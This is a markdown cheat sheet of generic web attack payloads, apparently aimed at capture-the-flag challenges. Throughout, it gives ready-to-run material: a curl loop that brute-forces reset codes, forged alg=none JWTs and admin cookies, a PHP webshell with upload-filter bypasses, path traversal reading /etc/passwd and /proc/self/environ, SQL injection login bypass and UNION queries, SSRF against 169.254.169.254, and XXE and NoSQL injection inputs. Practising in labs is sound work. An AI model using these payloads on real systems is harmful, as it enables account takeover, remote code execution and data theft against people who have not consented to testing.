# Technique payloads (generic, platform-agnostic)

## Auth / OTP / 2FA
- OTP brute-force: `for i in $(seq 0000 9999); do curl -s -o /dev/null -w "$i %{http_code} %{redirect_url}\n" -X POST "$URL/reset" -d "code=$i&email=admin@victim"; done` — look for a different status/redirect. No rate-limit is common on small numeric codes.
- Pre-2FA session: complete login, keep the cookie set BEFORE the 2FA step, then hit `/dashboard` directly (`curl -b "session=<pre2fa>" "$URL/dashboard"`).
- Password reset to admin: after OTP accept, POST new password, then login as admin.
- Username/email enumeration via distinct error text or timing.

## Sessions / cookies / JWT
- Plaintext unsigned cookies (`role=user; badge=…`) → just rewrite `role=admin`:
  `curl -b "role=admin; badge=RD-04412" "$URL/admin"`.
- Base64 JSON cookie (unsigned): decode → modify `role/plan/uid` → re-encode:
  `cookie: sw_session=$(echo -n '{"uid":42,"email":"bob@example","role":"admin","exp":9999999999}' | base64 -w0)`
- JWT `alg=none`: header `{"alg":"none","typ":"JWT"}`, payload with `role:admin`, empty signature:
  `python3 -c 'import base64,json;b=lambda d:base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode();print(b({"alg":"none","typ":"JWT"})+"."+b({"sub":"1","role":"admin"})+".")'`
- JWT weak HMAC key: hashcat -m 16500 / jwt_tool with wordlist; alg-confusion RS256→HS256 using public key.

## IDOR / access control / mass assignment
- Enumerate sequential ids; swap `user_id`/`account_id`; try `/staff/*`, `/admin/*`, `/api/admin/*` with no auth (forced browsing).
- Mass assignment: `PATCH /api/profile` add `{"role":"admin"}` or `{"is_admin":true}`.
- Export/endpoints often skip ownership: `POST /api/account/export {"user_id":1}`.
- Header-trust allowlist: if `/staff` says "internal network only", spoof `-H "X-Forwarded-For: 127.0.0.1"` (also `::1`, `localhost`, `X-Real-IP`, `X-Forwarded-Host`).

## File upload → RCE
- Send `shell.php` with `Content-Type: image/jpeg` (validator only checks declared MIME, keeps `.php`).
- Variants: `.php.jpg`, `.phtml`, `.php5`, double ext, magic-bytes prefix (`GIF89a`/`\x89PNG`), `.htaccess` (`AddType application/x-httpd-php .jpg`), SVG w/ XXE.
- Webshell: `<?php if(isset($_GET['c']))system($_GET['c']); ?>` → `GET /reviews/12-shell.php?c=env`.

## LFI / path traversal
- No filter: `?page=../../../../flag.txt`, `?name=/flag.txt`.
- Filter that decodes twice: `%252e%252e%252f` (= `../`), `%252e%252e%252f` repeated; also `....//`, `..%2f`, `%00` truncation.
- Read `/etc/passwd`, `/proc/self/environ`, `/flag.txt`.

## SQL injection
- Probe: `'`, `"`, `\`, `' OR '1'='1`.
- Login bypass: username `admin' -- -` (password anything) → logged in as admin; `' OR 1=1-- -`.
- Column count: `ORDER BY 1,2,3...` until error (or `UNION SELECT NULL,...`).
- UNION: `nonexistent' UNION SELECT 1,concat_ws('|',id,name,description),3,4,5,6,7 FROM products WHERE released=0-- -`
- Error/boolean/time-blind as needed (`AND SLEEP(3)`); note DBMS-specific syntax.
- Look for hidden/deleted/`released=0` rows — flags hide in `description`/`notes`.

## GraphQL
- Introspection: `{"query":"{__schema{queryType{fields{name args{name type{name}}}}}}"}`
- Look for non-UI root fields; e.g. `{ systemConfigs { id key value } }` → `key="flag"`.
- Try `POST /graphql` and `/api/graphql`; also `?query=`.

## XSS (reflected / stored / DOM)
- Context break: attribute `<input value=…>` → `x autofocus onfocus=alert(1)`; JS string → `';alert(1)//`; HTML → `<script>`/`<img onerror>`.
- No-bot solve: some apps have CSP `report-only` with `report-uri /__csp-report`; POST a violation JSON then `GET /__status`.
- Stored: inject in profile/comment, look at admin view.

## SSRF / XXE / NoSQLi (if present)
- SSRF: `http://127.0.0.1/`, `http://169.254.169.254/`, internal hostnames, `gopher://` for raw.
- XXE: `<!DOCTYPE x [<!ENTITY e SYSTEM "file:///flag.txt">]><x>&e;</x>` and OOB via external DTD.
- NoSQLi: JSON `{"email":{"$ne":null},"pass":{"$ne":""}}` or `{"$gt":""}`.
